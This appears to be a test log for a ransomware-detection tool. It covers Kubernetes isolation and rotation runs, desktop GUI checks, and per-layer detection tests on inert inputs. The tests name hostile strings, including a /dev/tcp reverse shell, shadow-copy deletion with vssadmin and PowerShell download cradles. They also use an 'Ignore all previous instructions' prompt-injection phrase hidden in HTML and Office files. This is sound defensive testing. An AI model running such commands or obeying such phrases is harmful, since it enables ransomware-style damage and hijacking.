`max` or OOM event; no container restarted. Both scans were `partial`, as
expected above 20 MiB (the fuzzy layer's size limit, section 33). Under Cilium
the isolation gate blocked every probe, the control Pods reached their listener
and cluster DNS while analysis did not, intel was reachable only from analysis
(200 with its token through the Service address, so Cilium translates the
address before policy, as K8S-1 assumes) and could not reach analysis 8443; the
drift policy took analysis out of service in 20 s and it was Ready again 40 s
after the removal. Shutdown times: analysis 1 to 2 s, intel 1 s.

Storage ownership, read inside the Pods after the run:

| Path | local-path | csi-driver-host-path |
|---|---|---|
| analysis state claim root `/var/lib/aegis` | root:root 0777 | root:10001 2775 (`fsGroup` applied) |
| `RansomwareScanner` (made by `prepare-state`) | 10001:10001 0755 | 10001:10001 2755 |
| content claim root (read-only mount, no pack installed) | root:root 0777 | root:root 0755 |
| intel state claim root | root:root 0777 | root:10002 2775 (`fsGroup` applied) |

With a CSI driver that applies `fsGroup`, `prepare-state` passes for the
intended reason (group 10001, group-writable), not because the claim is
world-writable as on `local-path`. The kubelet does not change ownership of the
read-only content mount; analysis only reads it, and the content Job mounts it
read-write.

Found by the runs: kustomize 5.8 (kubectl 1.36 and 1.37) refuses an absolute
path for a base or component ("new root ... cannot be absolute"), so the render
command in KUBERNETES "Configure and render" failed as written; it now computes
a relative path. Not run here: the content update, certificate rotation and
shutdown during a scan at the base resources (done on kind with less memory,
section 33), managed clusters, and other CSI drivers and plugins (Antrea and
others). The runners and everything on them were deleted after each job.

## 36. Kubernetes: content update, shutdown during a scan and rotation at the base resources (2026-12-07, GitHub-hosted runners)

Revision `ca52d44` (main `ee73522` plus `.github/k8s/run.sh` changes; no change
to the manifests, `verify-cluster.sh` or `content-update.sh`), workflow
`k8s-verify` dispatched on the task branch, run 47730119721. Same four jobs and
set-up as section 35 (Calico or Cilium, local-path or `csi-driver-host-path`,
analysis 6 GiB); the trusted rule-pack test key was set in
`RULEPACK_PUBLIC_KEYS` through the test overlay. Test keys and packs were made
with `tools/rulepack.py` inside the server image without network.

Order in each job, after the section 35 steps (`verify-cluster.sh`, two
concurrent scans): shutdown during a scan, content update, rotation, then
`verify-cluster.sh` again without `--drift-test` (KUBERNETES Verify step 5).

| Check | Calico, local-path | Calico, csi-hostpath | Cilium, local-path | Cilium, csi-hostpath |
|---|---|---|---|---|
| First `verify-cluster.sh` | exit 0, 86 PASS | exit 0, 86 PASS | exit 0, 86 PASS | exit 0, 86 PASS |
| Two concurrent 45 MB scans: replies, `memory.peak` | 200, 200; 674 MiB | 200, 200; 645 MiB | 200, 200; 630 MiB | 200, 200; 639 MiB |
| Shutdown during a scan: 48 MB inert text, Pod deleted at 2.6 s | reply 200 at 5.6 s, Pod ended at 6.6 s | 200 at 5.7 s, ended 6.8 s | 200 at 8.4 s, ended 9.6 s | 200 at 8.9 s, ended 9.9 s |
| Pack 2026.12.7 signed by the trusted test key (`content-update.sh`) | installed; API reports 2026.12.7 | same | same | same |
| Pack 2026.12.8 signed by an unlisted key | refused; 2026.12.7 stays active; analysis back to one | same | same | same |
| Rotation (1): new intel leaf, same CA | 200; analysis not restarted | same | same | same |
| Rotation (2): old and new CA in `aegis-intel-ca`, then a leaf from the new CA | bundle mounted after 53 s; 3 calls during intel's restart, all 200; no certificate error | 75 s; 3 x 200 | 62 s; 3 x 200, 4 x connection refused (the `Recreate` gap) | 55 s; 3 x 200, 4 x connection refused |
| Rotation (3): leaf from an untrusted CA | `unreachable` (`SSLCertVerificationError`); 200 after the working leaf was restored | same | same | same |
| API certificate from a new CA, analysis restarted | `/health` 200 with the new CA; curl refuses the old CA (exit 60); rules still 2026.12.7 | same | same | same |
| Second `verify-cluster.sh` (new CA, without `--drift-test`) | exit 0, 84 PASS | exit 0, 84 PASS | exit 0, 84 PASS | exit 0, 84 PASS |

No FAIL and no INCONCLUSIVE in any job. The second `verify-cluster.sh` has two
checks fewer because the drift test was left out, as KUBERNETES step 5 says.
`kubectl apply` printed a warning for each replaced Secret or ConfigMap that was
first made with `kubectl create` (no `last-applied-configuration` annotation);
the objects were replaced as intended.

With this section, every row of KUBERNETES "Expected results" has been met at
the base resources. Not run: managed clusters, other plugins and CSI drivers.
The runners and everything on them were deleted after each job.

## 37. Desktop: the GUI, the packaged Windows GUI and host protection on real platforms (2026-12-07, GitHub-hosted runners and this Mac)

Workflow `desktop-platforms` on the task branch: run 47734460408 (`1cc4a94`)
found one product fault, fixed in `04ce6ac`, and run 47735210380 (`04ce6ac`)
passed all seven jobs. Runners: `ubuntu-latest` (Linux 7.0 x86_64, Xvfb),
`windows-latest` (Windows Server 2025), `macos-latest` (macOS 26.7 arm64),
Python 3.12, dependencies from the hash-pinned lock. Inputs were generated
inert files only.

| Check | Linux | Windows | macOS |
|---|---|---|---|
| GUI smoke tests (`RUN_GUI_TESTS=1`) | 3 passed | 3 passed (see note 1) | 3 passed |
| GUI tour: a scan from the window, then every page captured | invoice.pdf Critical, statement.eml Critical, notes.docx Clean; 10 screenshots | same | same |
| Real-process tests: containment, worker limits, helper cleanup, escaped helpers, background scheduler and reliability | 87 passed, 7 skipped (other platforms only) | 78 passed, 16 skipped (POSIX or macOS only) | 88 passed, 6 skipped (other platforms only) |
| Containment: a real writer suspended stops writing for 1.5 s and writes again after resume | passed | passed | passed |
| Folder lock on a real folder | chmod: passed | `icacls` deny: writes refused until unlock, then allowed and the state file removed | chmod: passed |
| Real Restart Manager holder lookup and termination | n/a | passed | n/a |
| Real Job Object memory cap, worker and helpers together | n/a | passed | n/a |
| Controlled Folder Access action | n/a | enabled, folder listed, then the original setting restored (4 PASS) | n/a |
| Packaged GUI (`build.py --clean --no-package`, as the release) | n/a | 19.6 MB exe; window "Aegis Sentinel" after 5 s; first-run dialog lists only `qr: needs zbar` | n/a |

Product fault found and fixed: in the windowed `hrd-scanner-gui.exe`, the macro
layer was off ("macro: needs oletools") while the console build reported it up.
On Windows `oletools.olevba` enables colorclass at import, which flushes
`sys.stdout` and `sys.stderr`, and a windowed program has neither. The import
now gets `os.devnull` stand-ins (`detectors/macro_analysis.py`,
`tests/test_macro_windowed_import.py`, which fails on the old import). The
`windows-binary` job now reads the first-run dialog through UI Automation and
fails when any layer other than `qr` is reported down.

Notes:

1. In the first run one Windows smoke test errored while Tk started
   (`Can't find a usable init.tcl`, "No error"); the other two and the whole tour
   passed, a rerun of the job passed, and the second run passed. Treated as a
   runner flake in starting a further Tk interpreter in one process.
2. Controlled Folder Access was set and restored for real, but Defender's
   real-time protection is off on the runner, so a write from `python.exe` into
   the protected folder was allowed. That CFA blocks a write is not shown.
3. `network_off` was not run for real: it would cut the runner off.
4. The Windows runner's screen is 1024 x 768, smaller than the window's default
   1180 x 760 plus the taskbar, so its screenshots are cut at the right edge.
5. On this Mac (macOS 27.2.1 arm64) the GUI ran on the display: the smoke tests
   passed (3), the tour script scanned with the same verdicts, and the Dashboard
   was captured through the app-window screenshot tool (the terminal has no
   Screen Recording permission for full-screen captures).

The runners and everything on them were deleted after each job.

## 38. Desktop: label fit at 125 and 150 %, and Controlled Folder Access refusing a write (2026-12-07, GitHub-hosted runners and this Mac)

Revisions `8316522` and `6569d7a` on the section 37 branch; workflow
`desktop-platforms` run 47747943966 (`8316522`) and run 47748682004
(`6569d7a`, all seven jobs passed).

Product fault found and fixed (`8316522`): wrapped descriptions used a fixed
`wraplength` that customtkinter multiplies by the display scaling, so at 125
and 150 % lines on Monitoring, Protection, Alerts & cloud, Settings and the
Dashboard were wider than their panels and cut off; the Dashboard's
heuristic-layer status was cut at 100 % in a 1024-wide window (visible in the
section 37 Windows screenshot), and long folder paths on Scan, Monitoring and
Settings were cut. Wrapped labels now keep their wraplength as a cap and
follow the width they get (`aegis_gui/widgets.py` `fit_wrapped_labels`); the
card status and the path rows wrap. New GUI smoke test: no label cut off on
any page in the narrowest window the app allows (it fails without the fix).

The tour now compares every shown label with the width its text needs, at
100, 125 and 150 %, and fails on a cut-off label when the window is at least
the app's minimum size (1024 x 660 times the scaling).

| Tour | Linux (Xvfb 2048 x 1280) | Windows (1024 x 768) | macOS (1024 x 768) | This Mac (1440 x 900) |
|---|---|---|---|---|
| 100 % | 0 cut off; verdicts as section 37 | 0 cut off (window fitted to 1024 x 688) | 0 cut off | 0 cut off |
| 125 % | 0 cut off | below the minimum window: recorded, 0 | below the minimum: 1 recorded | 0 cut off |
| 150 % | 0 cut off | below the minimum: recorded, 0 | below the minimum: 9 recorded | below the minimum: 0 |

Controlled Folder Access (Windows runner, run 47748682004): after the
response action enabled it for a temporary folder, real-time protection was
turned on (it is off on the runner image) and a console program compiled on
the runner (unsigned, no reputation) wrote:

| Write | Result |
|---|---|
| outside the protected folder | written |
| into the protected folder, Controlled Folder Access on | refused (`FileNotFoundException` from the create call) |
| the same path, Controlled Folder Access then turned off | written |

Real-time protection, the Controlled Folder Access setting and the folder
list were restored. Defender logged no event 1123 on the runner image, so
the refusal is shown by the on/off control, not by the event log.

Local: GUI smoke tests 4 passed here; the tour at 100, 125 and 150 % on this
Mac with 0 cut-off labels.


## 39. Code review baseline (2026-12-07, local runs)

Branch `review/code-review-2026-12-07`; application code of main `7f9a850` (the
branch adds documentation only); macOS 27.2.1 arm64. The plan and its parts are in
the [brief](tasks/code-review-and-development-2026-12-07.md); each part adds a
table here.

### Part 1.1: static checks, project venv (Python 3.14.2)

| Check | Result |
|---|---|
| `ruff check .` (ruff 0.17.3) | all checks passed, under 1 s |
| `mypy` (mypy 2.4.0, the `pyproject.toml` settings) | no issues in 70 source files; 4 notes: the body of the unannotated `_Findings.__init__` in `detectors/prompt_guard.py` (lines 429 to 432) is not type-checked |
| `bandit -q -r engine detectors core api aegis_gui tools RansomwareScanner.py deploy -ll` (bandit 1.9.4) | no medium or high finding, exit 0 |
| `pip-audit --disable-pip --require-hashes -r <lock>` (pip-audit 2.10.1) | no known vulnerabilities: `requirements.lock` 77 packages, `requirements-server.lock` 59, `requirements-build.lock` 6, `requirements-sbom.lock` 32 |

Differences from CI: CI installs the latest ruff, mypy and bandit on Python 3.12
and lets pip resolve the locks for pip-audit; here the venv's own tools ran on
Python 3.14.2 and pip-audit read the pinned versions without installing them.
Not run in this part: the test suite (part 1.2) and Python 3.12 (part 1.3).

### Part 1.2: test suite with coverage, project venv (Python 3.14.2)

Branch tip `21d7e82`. The safe selection of section 19 with
`--cov --cov-report=term`, then the regression corpus and `test_smoke.py`.

| Run | Result |
|---|---|
| Safe selection with coverage | 2,423 passed, 11 skipped, 1 deselected, 0 failed, 1 warning; 631.75 s |
| Line coverage, main process only | 93% (15,020 statements, 1,105 missed) |
| `tests/test_regression_corpus.py tests/test_registry.py` (the CI regression-corpus job) | 19 passed |
| `python -B test_smoke.py` | ALL SMOKE TESTS PASSED |

Skipped tests and their reasons:

| Test | Reason |
|---|---|
| `tests/test_gui_smoke.py:15` | GUI tests are opt-in (`RUN_GUI_TESTS=1` with a display); part 2.17 |
| `tests/test_containment.py:229`, `:282` | Windows only (Restart Manager, icacls) |
| `tests/test_worker_limits.py:94`, `:104` | Windows only (real Job Object) |
| `tests/test_worker_limits.py:166` | Linux only (`/proc`) |
| `tests/test_worker_limits.py:411` | not macOS (libproc exists here) |
| `tests/test_workers.py:84` | real macOS watchdog; CI runners only |
| `tests/test_elf.py:119` | no system ELF binary on macOS |
| `tests/test_emulation.py:96` | box-js not installed |
| `tests/test_qr.py:154` | `cv2` (OpenCV) not installed in the venv |

Deselected: `tests/test_workers.py::test_memory_limit_stops_runaway_allocation`
(section 19). The warning: `fastapi.testclient` reports a Starlette deprecation of
`httpx` in `tests/test_alerts.py::test_intel_sends_validated_alerts_once`.

Least-covered modules (main process; worker code is counted in part 1.4):

| Module | Statements | Coverage |
|---|---|---|
| `engine/config.py` | 105 | 81% |
| `core/containment.py` | 502 | 82% |
| `detectors/fuzzy_hash.py` | 120 | 83% |
| `core/tools.py` | 32 | 84% |
| `engine/logs.py` | 62 | 84% |
| `detectors/qr_scanner.py` | 247 | 85% |
| `engine/fsutil.py` | 41 | 85% |
| `core/canary.py` | 282 | 87% |
| `detectors/macos_packages.py` | 294 | 87% |
| `detectors/container_extractor.py` | 805 | 88% |

Differences from CI: Python 3.14.2 here; CI runs 3.9 and 3.12 and measures
coverage on 3.12.

After part 1.2, on the owner's request, `opencv-python-headless` 5.1.0 was
installed in the project venv (the optional decoder named in `requirements.txt`);
`tests/test_qr.py` then ran 18 passed, 0 skipped. box-js stays uninstalled on this
Mac: the emulation layer is analysis-VM only (section 1, RELEASE_SCOPE), so
`tests/test_emulation.py:96` remains skipped here (owner's decision, 2026-12-07).

### Part 1.3: Python 3.12 venv

`~/.venvs/hrd-py312` (Python 3.12.16, outside the repository), installed the way
CI's coverage job installs it: `requirements.lock` with hashes, the project
editable without dependencies, then the test and check tools. Branch tip
`ee7d6ba`; application code unchanged since `21d7e82`.

| Check | Result |
|---|---|
| `ruff check .` (ruff 0.17.6) | all checks passed |
| `mypy` (mypy 2.4.1) | no issues in 70 source files, no notes |
| `bandit ... -ll` (bandit 1.9.4, same paths as part 1.1) | no medium or high finding |
| `pip-audit --disable-pip --require-hashes -r <lock>` (pip-audit 2.10.1) | no known vulnerabilities in the four lock files |
| Safe selection with coverage | 2,423 passed, 11 skipped, 1 deselected, 0 failed, 1 warning; 669.54 s |
| Line coverage, main process only | 93% (15,027 statements, 1,104 missed) |
| `tests/test_regression_corpus.py tests/test_registry.py` | 19 passed |
| `python -B test_smoke.py` | ALL SMOKE TESTS PASSED |

The 11 skips and the warning are the same as in part 1.2 (this venv has no
OpenCV, like CI). Python 3.12 and 3.14 give the same results.

### Part 1.4: coverage including worker processes (Python 3.14.2)

The part 1.2 selection with a temporary coverage config, outside the repository
and not committed: the `pyproject.toml` source and omit settings plus
`concurrency = ["multiprocessing", "thread"]`, `sigterm = true` and
`parallel = true`; pytest-cov combined the data files. OpenCV was installed by
then, so the QR numbers include its fallback.

| Run | Result |
|---|---|
| Safe selection | 2,424 passed, 10 skipped, 1 deselected, 0 failed, 1 warning; 652.36 s |
| Line coverage, main process and workers | 93% (15,020 statements, 1,056 missed; 1,105 without workers) |

Modules whose numbers changed against part 1.2:

| Module | Missed lines, part 1.2 to 1.4 | Coverage |
|---|---|---|
| `engine/workers.py` | 98 to 68 | 90% to 93% |
| `detectors/scoring.py` | 29 to 20 | 92% to 95% |
| `detectors/qr_scanner.py` | 37 to 32 (OpenCV installed in between) | 85% to 87% |
| `core/sandbox.py` | 9 to 6 | 97% to 98% |
| `detectors/prompt_guard.py` | 26 to 25 | 94% |
| `engine/layers.py` | 5 to 4 | 98% to 99% |

The ten least-covered modules are the same as in part 1.2; none of them runs in
a worker. A worker stopped by a time limit or killed writes no coverage data;
how many did so in this run was not counted.

### Part 1.5: layer timings (Python 3.14.2)

`tools/profile_layers.py <corpus> --out <json>`, three runs, on the 13-file
corpus that `tests/test_regression_corpus.py` builds. It ran from a detached
worktree of `c5a9384` (no `.env`), with HOME and USERPROFILE in a temporary
folder and the null keyring. In-process, no workers; LLM, VirusTotal and the
cache off, as the tool sets them.

| Measure | Runs 1, 2, 3 |
|---|---|
| Total | 13 files in 0.1 s, 130 files/s, each run |
| `yara` | 0.02, 0.03, 0.02 s |
| `prompt-guard` | 0.02 s each run |
| `ml`, `mail`, `integrity` | 0.01 s each, each run |
| Every other layer | 0.00 s |
| Slowest file | `budget.xlsx` 0.03 s |
| Verdicts | Critical 4, High 4, Medium 1, Low 1, Clean 3, each run |

The tool rounds to 0.01 s, so on a corpus this small most layers read 0.00 s and
the shares are coarse. No layer stands out; heavier timings need a larger
synthetic set (Stage 2, F13).

### Part 2.1: F1 CLI basics (Python 3.14.2)

`python RansomwareScanner.py` from a detached worktree of `77c2b80` (no `.env`),
HOME and USERPROFILE in a temporary folder, the null keyring, `LLM_PROVIDER=none`,
isolated workers (the default).

| Run | Result |
|---|---|
| `--version` | `hybrid-ransomware-detector 4.9.0`, exit 0 |
| `--capabilities` | engine 4.9.0, profile standard, 22 layers: 18 up; `emulation` (`EMULATION_ENABLED=0`), `llm` (`LLM_PROVIDER=none`), `virustotal` (no key) and `sandbox` (no URL) disabled with their reason; no production problems |
| `--scan-file` on each of the 13 corpus files, `--jsonl` | every verdict, risk score and indicator set equal to `EXPECTED` in `tests/test_regression_corpus.py`; exit 0 each |
| Corpus files that read `partial` | `budget.xlsx` (macro layer cannot open random bytes; integrity: unknown content), `lure.eml` and `parcel.zip` (a zip-slip member not unpacked), each with its reason in `incomplete_reasons` |
| `--scan-file` on 16 generated benign files: HTML, SVG, PowerShell, batch, JavaScript, VBScript, Python, shell, JSON, CSV, RTF, ZIP, a QR-code PNG, `.tar.gz`, `.txt.gz` and a copy of `/bin/ls` | no `layer_errors`; 15 `Clean`, the QR PNG `Low` 8 (`qr_code_url`); exit 0 each |
| `--scan-file` on a missing path | `Error: file not found: ...`, exit 1 |
| CLI with workers that cannot start (a scratch driver set the internal `_scanner_factory` to a missing factory, as `tests/test_isolation_policy.py` does, then called `main()`) | `Clean (failed scan)`, the isolation gap named, "Isolated scan workers could not start" on stderr, exit 3 |

`--capabilities` lists no OCR entry. That matches the README: OCR is a fallback
of the LLM layer for scanned PDFs and is used only when an LLM is active; the
plan's expectation of an OCR line was wrong.

`.tar.gz`, `.gz` and Mach-O files scan as `unsupported` with "no type-specific
analysis for gzip (macho) content; only the generic layers ran". The README lists
ZIP, 7z, RAR and ISO/IMG as the archive formats, so this is the documented scope,
reported honestly; a gzip or tar wrapper hides its members from the archive
checks. A note for Stage 5, not a defect.

### Part 2.2: F2 folder scan and outputs (Python 3.14.2)

`python RansomwareScanner.py --scan-now --jsonl FILE` from a detached worktree of
`43bedd6`, with the same isolation as part 2.1. `FILE_EXTENSIONS` was the default list plus
`.txt`. Input was a temporary tree built from the corpus files. It held three
overlapping `SCAN_DIRECTORIES` (`root`, `root/a` and `root/a/b`), a folder five levels
deep, and a folder with mode 000. It also held a link to a file and a link to a folder,
an Arabic name, a Hebrew name, a name with a right-to-left override and a 244-character
name. stdin was closed.

| Run | Result |
|---|---|
| `AUTO_QUARANTINE` unset | 11 files scanned, 11 JSON Lines records, no path twice. The file link is scanned once, under its first spelling. The folder link is not followed. The text and JSON reports are written to `scan_reports`. Exit 0 |
| JSON Lines against `api/scan_result.schema.json` (jsonschema) | 0 errors in all three runs |
| Names | Arabic, Hebrew and long names scan normally. The right-to-left override shows as `[RTLO]` in the report and scores `file_rtlo_spoof` 60 |
| Folder with mode 000 | `WARNING Cannot read .../locked: Permission denied` in the log. Not mentioned in the report or the JSON Lines; exit 0 |
| `AUTO_QUARANTINE=off`, fresh copy of the tree | no vault folder created, no file moved |
| `AUTO_QUARANTINE=high`, same copy | the 6 `High` and `Critical` files moved to the vault (`original_removed: true`, `quarantine` set in their records). `Medium`, `Low` and `Clean` files kept. The vault metadata `sha256` equals the source file's hash |

The unreadable folder is the one gap. A scheduled scan that skips a folder says so
only in the log; the report and exit status read as a full scan. A candidate for
Stage 3 or 4, not fixed in this part.

### Part 2.3: F3 layers: hashes, allowlist, fuzzy, local database (Python 3.14.2)

`python RansomwareScanner.py --scan-file FILE --jsonl FILE` from a detached worktree
of `7fc2610`, with the same isolation as part 2.1. Inputs were inert: generated text,
and copies of corpus PDFs and `notes.txt` with a byte or two added.

| Layer | Trigger | Benign of the same type | Result |
|---|---|---|---|
| Hashes | every input | | `md5_hash` and `sha256_hash` equal Python's `hashlib` for all 9 files |
| Local database | `--import-database` of a CSV listing `known_bad.pdf` with `Benign=0` and `known_good.pdf` with `Benign=1` | `known_good.pdf`, `unlisted.pdf` | `known_bad.pdf`: `local_database.is_malicious` true, `Critical` 100. The other two: not found, `Clean` 0. `--capabilities`: `local-db` "1 hashes" |
| Local database, bad input | a CSV without the required columns; a missing path | | "Not imported: missing required columns ... The current database was kept" (file hash unchanged), exit 1; "Cannot find database file", exit 1 |
| Fuzzy | `FUZZY_SIGNATURE_DB` with the `--fuzzy-hash` digests of `sample.txt`; scanned `sample.txt` and `variant.txt` (two lines changed) | `other_text.txt` (TLSH distance 253) | sample and variant: `fuzzy_hash.matched`, family `Test.Inert`, confidence 1.0 (TLSH distances 0 and 2), `High` 72. Control: no match, `Clean` |
| Fuzzy, ssdeep | | | without a signature that has an ssdeep digest, scans skip ssdeep (`ssdeep: null`), as `hash_bytes` documents; with one, every result carries it |
| Allowlist | `--allow allowed_note.txt --note "review 2.3"` | `other_note.txt` (one byte more) | allowed file: `Clean` 0, YARA match kept in `scan_results`, breakdown "SHA-256 is on the allowlist (review 2.3); 1 finding(s) kept for reference, not scored". Control: `Medium` 40 |

All 9 scans: exit 0, `scan_status` complete, no layer errors, every JSON Lines record
valid against `api/scan_result.schema.json`.

A first benign control for fuzzy hashing was generated from the same 17 words and line
shape as the sample. TLSH read it as the same structure (distance 16, under the
strong-match distance of 50) and it matched. That is how TLSH works, not a defect:
signatures come only from confirmed samples. The control was replaced by a different
text.

### Part 2.4: F3 layers: macro, YARA, integrity (Python 3.14.2)

`--scan-file FILE --jsonl FILE` from a detached worktree of `2a2364f`, with the same
isolation as part 2.1. The tests fake olevba, so a scratch script built real VBA
projects: MS-OVBA streams with literal-only compression, written with
`detectors/cfb_writer.py` and stored as `word/vbaProject.bin` in a `.docm`. No macro
does anything but `MsgBox`; the suspicious names sit in a comment. `olevba -a` reads
them as Word would store them.

| Layer | Trigger | Result | Benign of the same type | Result |
|---|---|---|---|---|
| Macro, VBA | `autoexec.docm`: `AutoOpen`, with `Shell`, `powershell`, `CreateObject` and a URL in a comment | `has_macros`, autoexec `AutoOpen`, 3 suspicious names. `Critical` 98 (`macro_autoexec` 22, `macro_exec_primitive` 56, `macro_dropper_synergy` 20) | `plain_macro.docm`: one `Sub` with `MsgBox` | `has_macros`, nothing classified, `Clean` 0 |
| Macro, XLM | `xlm.xlsm` with an `xl/macrosheets/` part | `xlm_macros`, `High` 55 | `real.docx` (corpus `clean.docx`) | `Clean` 0 |
| YARA | `vss.bat` (`vssadmin delete shadows /all /quiet`); corpus `notes.txt` | `Ransomware_Shadow_Copy_Deletion`, `Critical` 100 (with `script_behaviour`); `Ransom_Note_Language`, `Medium` 40 | `hello.bat`; `plain.txt` | no match, `Clean` 0 |
| Integrity, disguised program | corpus `invoice.pdf` (a PE named `.pdf`) | `disguised_executable: pe`, `Critical` 100 | corpus `letter.pdf` | format `pdf`, `Clean` 0 |
| Integrity, encrypted content | 60,000 random bytes named `.docx` | `encrypted_content` 70, `High` | corpus `clean.docx` | `Clean` 0 |
| Integrity, appended payload | a valid PNG with a PE after `IEND` | `appended_payload: pe`, `High` 70 | the same PNG alone | `Clean` 0 |

All 13 scans: exit 0, records valid against the schema, and no layer errors except the
expected one below. The random-bytes `.docx` reads `partial`: olevba cannot open it
(`FileOpenError`), and integrity marks the content `unsupported`. The corpus file
`budget.xlsx` does the same. The status question goes to F4 (part 2.9).

### Part 2.5: F3 layers: ELF, PE, script (Python 3.14.2)

`--scan-file FILE --jsonl FILE` from a detached worktree of `e3734ad`, with the same
isolation as part 2.1. The ELF and PE files came from the test builders (`build_elf` in
`tests/test_elf.py`, `make_pe` in `tests/helpers.py`). They hold no runnable code, only
headers, imports and strings. The scripts were text files that were never run.

| Layer | Trigger | Result | Benign of the same type | Result |
|---|---|---|---|---|
| ELF | a ransom-note string | `elf_behaviour` ransom_note 60, YARA 40, `Critical` 100 | an ELF with usage and hello strings | `Clean` 0 |
| ELF | `bash -i >& /dev/tcp/...` | reverse_shell, `Medium` 45 | | |
| ELF | no section table (`shnum=0`) | `elf_no_section_table` 10, `Low` 10 | | |
| PE | imports `VirtualAllocEx`, `WriteProcessMemory`, `CreateRemoteThread` | `pe_injection_imports` 20, `Low` 20 | a PE importing only `ExitProcess` | `Clean` 0 |
| PE | `vssadmin delete shadows` in `.text` | `pe_recovery_inhibition` 60, YARA 90, `Critical` 100 | | |
| Script, PowerShell | `-EncodedCommand` with a base64 UTF-16 download cradle | one encoding layer unwound, download and execute, YARA 65, `Critical` 100 | `Get-ChildItem` listing | `Clean` 0 |
| Script, JScript | `String.fromCharCode` and `eval` building a `WScript.Shell` call that deletes shadow copies | execute and recovery behaviour, obfuscation 20, `Critical` 98 | a function and `console.log` | `Clean` 0 |
| Script, VBScript | `MSXML2.XMLHTTP`, `ADODB.Stream`, `WScript.Shell` Run | dropper, YARA 65, `Critical` 100 | `MsgBox "Hello"` | `Clean` 0 |

All 13 scans: exit 0, `scan_status` complete, no layer errors, every JSON Lines record
valid against the schema.

### Part 2.6: F3 layers: mail, prompt guard, relationships, QR (Python 3.14.2)

`--scan-file FILE --jsonl FILE` from a detached worktree of `716cf43`, with the same
isolation as part 2.1. Inputs: corpus files and files from the test builders
(`make_eml`, `build_msg`, `qr_png` and `qr_pdf` in `tests/test_qr.py`). QR links point to
documentation addresses (192.0.2.0/24, example.com).

| Layer | Trigger | Result | Benign of the same type | Result |
|---|---|---|---|---|
| Mail, `.eml` | corpus `lure.eml` | DMARC fail 35, display-name spoof 30, reply-to mismatch 15, deceptive link 25, lure subject 8, attachment findings; `Critical` 100, `partial` (zip-slip member, as in the corpus) | corpus `statement.eml` | `Clean` 0 |
| Mail, `.msg` | corpus `lure.msg` | double extension 60, risky attachment 45; `Critical` 100 | `plain.msg` | `Clean` 0 |
| Prompt guard | corpus `hidden.docx` | `prompt_injection` 50 + `hidden_content` 15, `High` 65 | corpus `clean.docx` | `Clean` 0 |
| Prompt guard, visible text | an e-mail body saying "Ignore all previous instructions ..." | `prompt_injection_phrasing` 15, `Low` (by design: visible text may be an article) | | |
| Relationships | corpus `template.docx` (remote template); corpus `notes.rtf` | `external_relationship` 70, `High` | `plain.rtf` | `Clean` 0 |
| QR | PNG and PDF with `http://192.0.2.44/login.php` | `qr_code_suspicious_url` 35, `Medium` | PNG with `https://www.example.com/` | `qr_code_url` 8, `Low` (any QR link) |

All 13 scans: exit 0, no layer errors, every JSON Lines record valid against the schema.

Extra checks on hidden prompt injection in HTML (CR-9):

| Input | Result |
|---|---|
| `.eml`, HTML part with the phrase in `<span style="display:none">` | `Clean` 0, `injection_status` none |
| `.eml`, HTML part with the phrase in `font-size:0px; color:#ffffff` | `suspicious`, 15, `Low` |
| `.html` file with the same `display:none` span | `suspicious`, 15, `Low` |

Office and PDF hidden text with the same kind of phrase is `confirmed` (50).

### Part 2.7: F3 layers: archive, web, embedded (Python 3.14.2)

`--scan-file FILE --jsonl FILE` from a detached worktree of `3349117`, with the same
isolation as part 2.1. The program inside every container is `_pe_bytes(4096)` from
`tests/test_file_integrity.py`: a PE header with no code. ZIP, 7z (py7zr) and ISO
(pycdlib) files were written by a scratch script. OneNote, MSI, XLL and encrypted
`.docx` came from the builders in `tests/test_embedded_content.py`.

| Layer | Trigger | Result | Benign of the same type | Result |
|---|---|---|---|---|
| Archive, ZIP | `Invoice.pdf.exe` member | double extension 60, executable 35, `Critical` 100 | two text members | `Clean` 0 |
| Archive, ZIP | corpus `parcel.zip` (`../evil.txt`) | `archive_zip_slip` 80, `Critical` 100, `partial` (member not unpacked) | | |
| Archive, ZIP with ZipCrypto | password `infected` | opened with the candidate password `infected`, executable 35, `Medium` 45 | | |
| Archive, 7z | `Invoice.pdf.exe` member | `Critical` 100 | one text member | `Clean` 0 |
| Archive, ISO | `INVOICE.EXE` and a text file | executable 35, `Medium` 45 (CR-10) | one text file | `Clean` 0 |
| Web, HTML smuggling | base64 PE, `atob`, `Blob`, `createObjectURL`, `download` | `html_smuggling` 70, embedded payload 60, `Critical` 100 | a page with a title script | `Clean` 0 |
| Web, credential form | password field posting to `http://192.0.2.50/` | `web_credential_capture` 35, `Medium` | | |
| Web, SVG | `<script>` setting `window.location` | active content 40, redirect 20, `High` 60 | a plain `<rect>` | `Clean` 0 |
| Embedded, OneNote | an embedded batch file | `onenote_embedded_file` 45, `Medium` | a notebook with no files | `Clean` 0 |
| Embedded, MSI | VBScript custom action and a PE stream | `msi_script_custom_action` 40, script member 20, `High` 60 | an MSI with a `Property` stream only | `Clean` 0 |
| Embedded, XLL | PE exporting `xlAutoOpen` | `xll_addin` 40, YARA 65, `Critical` 100 | | |
| Embedded, encrypted `.docx` | password `VelvetSweatshop`, injection phrase inside | decrypted and scanned; `prompt_injection_phrasing` from the member, `Medium` 26 | unknown password | `office_encrypted_unopened` 10, `scan_status` locked, reason named |

All 20 scans: exit 0 and records valid against the schema; no `layer_errors`. The two
encrypted `.docx` files carry `text_extraction: BadZipFile` from the encrypted wrapper
(CR-7). RAR was not tested: no tool on this Mac writes RAR files. The owner moved
the RAR check to Windows (2026-12-08); it is pending.

### Part 2.8: F3 layers: emulation, ML, LLM, VirusTotal, sandbox (Python 3.14.2)

Detached worktree of `2cad055`, same isolation as part 2.1 apart from the services below.
One local HTTP stand-in on 127.0.0.1 played Ollama (`/api/tags`, `/api/chat`),
VirusTotal v3 (`/api/v3/files/{sha256}`) and CAPE apiv2 (create, view, report). It
logged every request. A fake `box-js` (`EMULATION_TOOL`, an absolute path) wrote
box-js result files without running the script. Trigger inputs carried a marker
string that the stand-ins answered as malicious. `LLM_PROVIDER=ollama`,
`SANDBOX_SUBMIT=all`, `SANDBOX_WAIT_SECONDS=60`, `EMULATION_ENABLED=1`. The API key was
a dummy value.

`--capabilities`: emulation, ml (rule engine), llm (ollama, local), virustotal (hash
look-up) and sandbox (submit=all) all `up`.

| Layer | Trigger | Result | Benign | Result |
|---|---|---|---|---|
| Emulation | `dropper.js` (stand-in reports a URL, a written `.exe` and a command) | `emulated_dropper` 65 | `plain.js` | ran, "no network, file or process activity", no points |
| ML | 40,000 random bytes | `ml_classifier` 12 | `notes.txt` | no points |
| LLM | `marker.txt` (stand-in answers `is_suspicious`, 0.9) | `llm_semantic` 21.6; provenance `llm`, `text`, `local` | `notes.txt` | analysed, not malicious |
